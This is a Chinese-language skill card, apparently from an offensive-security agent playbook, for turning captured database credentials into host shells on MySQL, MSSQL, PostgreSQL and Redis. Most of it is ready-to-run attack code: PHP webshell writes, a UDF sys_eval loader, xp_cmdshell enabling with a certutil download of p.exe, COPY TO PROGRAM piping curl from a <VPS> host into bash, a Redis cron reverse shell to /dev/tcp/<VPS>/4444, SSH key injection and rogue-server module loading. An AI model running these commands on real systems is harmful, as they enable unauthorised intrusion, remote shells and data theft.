---
name: db-privesc
aliases: ["数据库怎么提到root", "能往目录写文件吗", "插件目录可写怎么用", "redis改目录写马", "pg超级用户能执行命令吗"]
description: >-
  拿到数据库凭据（`root@%`、sa、postgres 超级用户、无认证 Redis）之后，要把数据库权限变成 **OS 命令 / 文件写 / 主机 shell** 时用。触发：
  `SELECT @@secure_file_priv` 回空串、`@@plugin_dir` 可写、`IS_SRVROLEMEMBER('sysadmin')=1`、
  `SELECT * FROM sys.servers` 有链接服务器、`pg_roles.rolsuper=t`、`redis-cli ping` 回 `PONG` 且 `CONFIG GET dir` 可改。
  产出：一条数据库→主机的可复现路径（向量 + SQL/命令原文 + OS 侧旁证 + 还原语句），或一条"只有数据面无 OS 层"的结论。
group: lpe
chain_stage: ⑪ 拿权后·提权
absorbed:
  - database-post-takeover-ops（写操作闸门 → 本卡只取"能否打出 OS 权限"这一面，拖库与改库审计留在原卡）
  - mysql UDF / OUTFILE / general_log 三路写文件
  - MSSQL xp_cmdshell / OLE Automation / CLR / 链接服务器链式执行
  - PostgreSQL COPY PROGRAM / pg_execute_server_program / plpython3u
  - Redis CONFIG 写文件四路 + 主从复制加载模块
version: 1.0.0
---

# 数据库提权（DB 凭据 → 主机权限）

## 一、触发信号

- MySQL/MariaDB：`mysql -h <TARGET> -u <USER> -p` 登录成功，`SELECT current_user()` 回 `root@%` 或 `app@10.%`；`SELECT @@secure_file_priv` 回空串（不限制）或指向可写目录。
- MSSQL：`SELECT IS_SRVROLEMEMBER('sysadmin')` 回 1；或 `fn_my_permissions(NULL,'SERVER')` 里有 `CONTROL SERVER`/`IMPERSONATE`；`sys.servers` 有别的实例。
- PostgreSQL：`SELECT rolsuper FROM pg_roles WHERE rolname=current_user()` 回 `t`；或 `pg_has_role(current_user,'pg_execute_server_program','member')` 回 `t`。
- Redis：`redis-cli -h <TARGET> ping` 回 `PONG`，`CONFIG GET dir`/`dbfilename` 可读且 `CONFIG SET` 回 `OK`。
- 复用的入口来源：配置文件泄露（`application.yml`/`wp-config.php`/`.env`）、`SELECT * FROM mysql.user` 里的空口令账号、Redis/MySQL 暴露在公网且未鉴权。
- 反向信号（DB→OS 这条路不存在，别硬打）：`secure_file_priv` 为 `NULL`、`plugin_dir` 不存在、`PROCESS` 权限也没有、`xp_cmdshell` 被策略永久禁用、PG 只有普通 `CONNECT`、Redis 托管版报 `NOPERM`、云托管 RDS/Cloud SQL → 转数据面（`database-post-takeover-ops`）。

## 二、判据

| 级别 | 门槛（两条都要满足才算这一档） | 记什么 |
|---|---|---|
| `confirmed` | ① DB 侧执行出**真实 OS 回显**：`sys_eval('id')` / `xp_cmdshell 'whoami'` / `COPY ... FROM PROGRAM 'id'` / `system.exec 'id'`；② **OS 侧独立旁证**：`curl http://<TARGET>/x.php?0=id` 回 `uid=`、`<COLLAB>` 的 nc 收到回连、`ssh -i key root@<TARGET>` 实测登进 | 向量 + SQL 原文 + 两处回显 + 还原语句 |
| `unverified` | 条件齐了但没走到 OS 回显：`CREATE FUNCTION` 成功但没 `SELECT sys_eval`；webshell 文件写成功但 HTTP 拉不到（webroot 未知）；写 crontab 成功但没等到触发；`MODULE LOAD` 成功但没执行 | 只进台账，不进战果 |
| `hint` | 只有权限定盘：`current_user()`=root@% / `sysadmin=1` / `rolsuper=t`，但还没确认任何可写落点；或只有 `FILE` 权限而 `secure_file_priv` 未查 | 记线索 + 缺哪一步 |
| `false-positive` | 看着像能出、实际打不通：`CREATE FUNCTION` 报 `ERROR 1126 Can't open shared library`（.so 架构/版本不匹配，不是 UDF 被禁）；`xp_cmdshell` 开了但 `EXEC` 回 NULL（服务账号无 cmd 权限）；PG 报 `must be superuser or have privileges of pg_execute_server_program`；`CONFIG SET dir` 回 OK 但 `SAVE` 报 `ERR`/权限拒绝；SSH key 写成功但 `PermitRootLogin no` 登不进 | 写清排除理由 |

硬门槛：**OS 侧必须有一条独立旁证**。数据库回显的 `uid=0` 是 UDF 自己拼的字符串，从主机侧再验一次才算数。

## 三、命令

### 3.1 权限定盘（四条查询决定走哪一路）

```bash
# MySQL / MariaDB
mysql -h <TARGET> -u <USER> -p'<PASS>' -e "SELECT @@version,@@version_compile_os,current_user(),@@plugin_dir,@@secure_file_priv,@@general_log; SHOW GRANTS FOR CURRENT_USER();"
# MSSQL
impacket-mssqlclient <DOMAIN>/<USER>:<PASS>@<TARGET> -windows-auth
#   SQL> SELECT SUSER_SNAME(), IS_SRVROLEMEMBER('sysadmin'), @@SERVICENAME, @@version;
#   SQL> SELECT name,product,data_source,is_rpc_out_enabled FROM sys.servers;
# PostgreSQL
psql "host=<TARGET> port=5432 user=<USER> password=<PASS> dbname=postgres"
#   SELECT version(); SELECT current_user, rolsuper FROM pg_roles WHERE rolname=current_user();
#   SELECT pg_has_role(current_user,'pg_execute_server_program','member');
# Redis
redis-cli -h <TARGET> -p 6379 -a '<PASS>' --no-auth-warning INFO server | head -5
redis-cli -h <TARGET> -p 6379 -a '<PASS>' --no-auth-warning CONFIG GET dir
redis-cli -h <TARGET> -p 6379 -a '<PASS>' --no-auth-warning ACL WHOAMI
```

`@@secure_file_priv`：空串=不限制，`NULL`=禁用写盘，路径=只能写该目录（三者决定 MySQL 走哪条）。

### 3.2 MySQL：OUTFILE / DUMPFILE / general_log

```sql
SELECT '<?php system($_REQUEST[0]);?>' INTO OUTFILE '/var/www/html/x.php';
SELECT 0x3c3f7068702073797374656d28245f524551554553545b305d293b3f3e INTO DUMPFILE '/var/www/html/y.php';
SET GLOBAL general_log_file='/var/www/html/g.php';   -- 有 SUPER 时最稳的一条（不需要 FILE）
SET GLOBAL general_log=ON;  SELECT '<?php system($_REQUEST[0]);?>';  SET GLOBAL general_log=OFF;
```

```bash
curl -s "http://<TARGET>/x.php?0=id"   # 判据：回 uid=81(mysql) 之类
```

坑：`INTO OUTFILE` **对已存在文件报 `ERROR 1086`**；`DUMPFILE` 只写单文件、可覆盖；目标目录要 mysqld 用户可写。

### 3.3 MySQL：UDF（root 权限下最短的一条）

```sql
SHOW VARIABLES LIKE 'plugin_dir';           -- 例 /usr/lib/mysql/plugin/
CREATE TABLE IF NOT EXISTS t_b(l longblob); LOAD DATA LOCAL INFILE '/tmp/udf.so' INTO TABLE t_b FIELDS TERMINATED BY '' LINES TERMINATED BY '';
SELECT l FROM t_b INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so';
SELECT sys_eval('id');                      -- 判据：uid=81(mysql) gid=81(mysql)
DROP FUNCTION sys_eval;
```

mysql 客户端连的时候要 `--local-infile=1`；`CREATE FUNCTION` 需要 `INSERT` on `mysql.func`（root@% 满足），只拿 `FILE` 权限时改走 §3.2 的 general_log。

### 3.4 MSSQL：xp_cmdshell / OLE / 链接服务器

```sql
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami & hostname';
EXEC xp_cmdshell 'certutil -urlcache -f http://<VPS>/p.exe C:\Windows\Temp\p.exe';
EXEC xp_cmdshell 'C:\Windows\Temp\p.exe';         -- 回连 <COLLAB>
EXEC sp_configure 'Ole Automation Procedures',1; RECONFIGURE;   -- xp_cmdshell 被策略禁用时走这两条
DECLARE @o int; EXEC sp_oacreate 'wscript.shell',@o OUTPUT; EXEC sp_oamethod @o,'run',NULL,'cmd /c whoami > C:\Windows\Temp\o.txt',0,1;
-- 链接服务器（跨实例）
EXEC sp_serveroption 'LS1','rpc out','true';
EXEC ('EXEC sp_configure ''show advanced options'',1;RECONFIGURE;EXEC xp_cmdshell ''whoami''') AT [LS1];
SELECT * FROM OPENQUERY([LS1],'SELECT @@version');
```

判据：`xp_cmdshell 'whoami'` 回 `nt service\mssqlserver` 或 `nt authority\system`；`EXEC (...) AT [LS1]` 返回行 = 已在另一台执行。

### 3.5 PostgreSQL：COPY PROGRAM

```sql
CREATE TABLE IF NOT EXISTS cmd_out(l text);
COPY cmd_out FROM PROGRAM 'id; hostname; id -u';
SELECT * FROM cmd_out;                                   -- 判据：uid=114(postgres)
COPY (SELECT '') TO PROGRAM 'bash -c "curl -fsS http://<VPS>/s|bash"';
COPY (SELECT '<?php system($_REQUEST[0]);?>') TO '/var/www/html/p.php';   -- superuser 写盘
SELECT pg_read_file('/etc/passwd',0,300);
CREATE EXTENSION IF NOT EXISTS plpython3u;
CREATE OR REPLACE FUNCTION pyexec(c text) RETURNS text AS $$ import subprocess; return subprocess.check_output(c,shell=True).decode() $$ LANGUAGE plpython3u;
SELECT pyexec('id');
```

`COPY ... FROM PROGRAM` 只需 `pg_execute_server_program` 角色（PG11+），不是非要 superuser。

### 3.6 Redis：写文件四路 + 主从加载模块

```bash
R="redis-cli -h <TARGET> -p 6379 -a <PASS> --no-auth-warning"
$R CONFIG SET dir /var/www/html; $R CONFIG SET dbfilename shell.php
$R SET x '<?php system($_REQUEST[0]);?>'; $R SAVE
$R CONFIG SET dir /var/spool/cron; $R CONFIG SET dbfilename root
$R SET x "\n* * * * * root bash -c 'bash -i >& /dev/tcp/<VPS>/4444 0>&1'\n"; $R SAVE
$R CONFIG SET dir /root/.ssh; $R CONFIG SET dbfilename authorized_keys
$R SET x "\n\nssh-rsa AAAAB3Nza... <COLLAB>\n\n"; $R SAVE
# 主从复制加载模块（可执行命令，依赖可控 redis 服务端）
python3 redis-rogue-server.py --rhost <TARGET> --rport 6379 --lhost <VPS> --lport 21000
$R SLAVEOF <VPS> 21000; $R CONFIG SET dbfilename exp.so; $R MODULE LOAD /tmp/exp.so; $R MODULE LIST; $R system.exec "id"; $R SLAVEOF NO ONE
```

判据：`curl "http://<TARGET>/shell.php?0=id"` 回 `uid=`；`ssh -i key root@<TARGET> id` 实测登录成功；`system.exec "id"` 回 `uid=999(redis)`。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| OS 命令回显（mysql/postgres/redis 用户） | 主机提权到 root | `linux-lpe` |
| OS 命令回显（MSSQL 服务账号） | Windows 提权到 SYSTEM | `windows-lpe` |
| webroot 写文件成功 | webshell → 加密马 + 隧道 | `memory-shell-implant`、`tunnel-c2` |
| sysadmin + 链接服务器 | 链式跳到另一实例/域内 SQL | `lateral-movement` |
| 数据库里的其他库口令/云 AK | 横向 + 数据面 | `host-credential-harvest` |
| 只有数据面权限 | PII 清点/导出/改库闸门 | `database-post-takeover-ops` |
| 云托管实例（RDS/Cloud SQL） | 无 OS 层，转数据面与云元数据 | 云与对象存储卡 |

## 五、常见假阴性

1. **`@@secure_file_priv` 空串就当全盘可写**：还受 mysqld 用户 UNIX 权限与 Ubuntu AppArmor 限制（`/var/www`、`/usr/lib/mysql/plugin` 常被 profile 拦）。写不进不是没权限，换 general_log 或 `CREATE TABLE ... DATA DIRECTORY`。
2. **`INTO OUTFILE` 报 `ERROR 1086` 就判没 FILE 权限**：那是"文件已存在"引发的报错；换新路径或 `DUMPFILE`。
3. **`CREATE FUNCTION` 报 `ERROR 1126 Can't open shared library`**：多数是 .so 架构或 MySQL 大版本不匹配（5.7 的 `lib_mysqludf_sys` 在 8.0 上符号不对），不是 UDF 面被关；用 8.0 编译版，或绕回 general_log。
4. **`EXEC xp_cmdshell 'whoami'` 回 NULL 就判死**：客户端只渲染第一个结果集、或服务账号无 cmd 权限都会 NULL。先 `EXEC xp_cmdshell 'echo ok'`，再 `SELECT @@SERVICENAME` 看服务账号，必要时看 SQL Server errorlog。
5. **`EXEC (...) AT [LS]` 报 `not configured for RPC`**：只是 `is_rpc_out_enabled=0`，链接仍在；`sp_serveroption ... 'rpc out','true'` 需要有 `ALTER ANY LINKED SERVER`。
6. **PG `rolsuper=f` 就放弃**：PG11+ 属于 `pg_execute_server_program` 即可 `COPY FROM PROGRAM`，有 `pg_read_server_files` 还能读任意文件。
7. **Redis 写 `authorized_keys` 后 sshd 拒载**：`SAVE` 出来的文件首部带 RDB 二进制头，新版 sshd 会因格式错误拒绝整文件。改用 cron 路线，或先把 RDB 头截掉再重存。
8. **`CONFIG GET dir` 当 webroot**：那是 dump 目录，不等于站点根；写 webshell 前必须确认真实绝对路径与属主（`ls -ld /var/www/html` 从别处拿）。
9. **云托管判"提不了权=没成果"**：RDS 没有 OS 层，成果停在数据面，按数据成果记，别记成漏洞不存在。

## 六、清理与留痕

- MySQL：`DROP FUNCTION sys_eval;`、删 plugin 下 `.so`、`DROP TABLE t_b;`、`SET GLOBAL general_log=OFF;`，删 webroot 落地的 `x.php/y.php/g.php`。
- MSSQL：`EXEC sp_configure 'xp_cmdshell',0; RECONFIGURE;`、关 OLE/CLR、删我们建的 CLR assembly 与链接服务器（`EXEC sp_dropserver 'LS2','droplogins'`）、`del C:\Windows\Temp\p.exe o.txt`。
- PostgreSQL：`DROP FUNCTION pyexec; DROP TABLE cmd_out; DROP EXTENSION plpython3u;`，删 `/var/www/html/p.php`。
- Redis：`SLAVEOF NO ONE`、`MODULE UNLOAD system`、`DEL x`、把 `dir`/`dbfilename` 还原成原值、删掉写进去的 cron 文件与 `authorized_keys` 行。
- 留痕：每步 `时间 | 库与账号 | SQL/命令原文 | 回显首行 | 还原语句` 写 `runs/db-privesc.md`；报告要能按 SQL 原文重放，写"用 UDF 提权"而没 SQL 等于没法复现。
- 别人的痕迹：库里的 `mysql.func` 已有陌生函数、`sys.servers` 已有陌生链接、Redis 有陌生 key → 记"非我方"，不删不改。

## 七、与相邻卡的分工

本卡只负责 **数据库凭据 → OS 命令/文件写**这一跳，并且只认 OS 侧旁证。数据库已经完全拿到之后的事（PII 扫全库、导出、改库前七条审计、写操作闸门）在 `database-post-takeover-ops`，本卡不重复。OS 到手后提权交 `linux-lpe` / `windows-lpe`，webshell 上线后的马与隧道交 `memory-shell-implant` / `tunnel-c2`；公网暴露的 MySQL/Redis 未授权直取走 `unauth-exploit`。
